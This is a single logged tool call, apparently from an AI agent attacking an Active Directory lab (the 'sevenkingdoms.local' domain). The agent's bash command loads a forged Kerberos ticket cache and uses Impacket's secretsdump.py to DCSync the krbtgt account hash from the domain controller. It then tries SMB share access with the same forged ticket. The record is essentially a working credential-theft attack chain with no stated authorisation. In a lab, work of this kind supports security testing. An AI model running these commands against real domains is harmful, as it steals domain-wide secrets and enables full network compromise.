# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","command":"export KRB5CCNAME=/home/djx/fakeadmin.ccache\nls -la /home/djx/fakeadmin.ccache 2\u003e/dev/null || ls -la fakeadmin.ccache 2\u003e/dev/null\necho '=== try DCSync SEVENKINGDOMS with forged ticket ==='\ntimeout 120 secretsdump.py -k -no-pass -just-dc-user SEVENKINGDOMS/krbtgt -dc-ip 192.168.56.10 'KINGSLANDING.sevenkingdoms.local' 2\u003e\u00261 | grep -v Cryptography | tail -15\necho '=== try smb admin check on .10 ==='\ntimeout 60 smbclient.py -k -no-pass -dc-ip 192.168.56.10 'KINGSLANDING.sevenkingdoms.local' -c 'shares' 2\u003e\u00261 | grep -v Cryptography | tail -10","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"export KRB5CCNAME=/home/djx/fakeadmin.ccache\nls -la /home/djx/fakeadmin.ccache 2\u003e/dev/null || ls -la fakeadmin.ccache 2\u003e/dev/null\necho '=== try DCSync SEVENKINGDOMS with forged ticket ==='\ntimeout 120 secretsdump.py -k -no-pass -just-dc-user SEVENKINGDOMS/krbtgt -dc-ip 192.168.56.10 'KINGSLANDING.sevenkingdoms.local' 2\u003e\u00261 | grep -v Cryptography | tail -15\necho '=== try smb admin check on .10 ==='\ntimeout 60 smbclient.py -k -no-pass -dc-ip 192.168.56.10 'KINGSLANDING.sevenkingdoms.local' -c 'shares' 2\u003e\u00261 | grep -v Cryptography | tail -10","timeout":240},"identifier":"dcsync_parent_with_forged_ticket"}
```

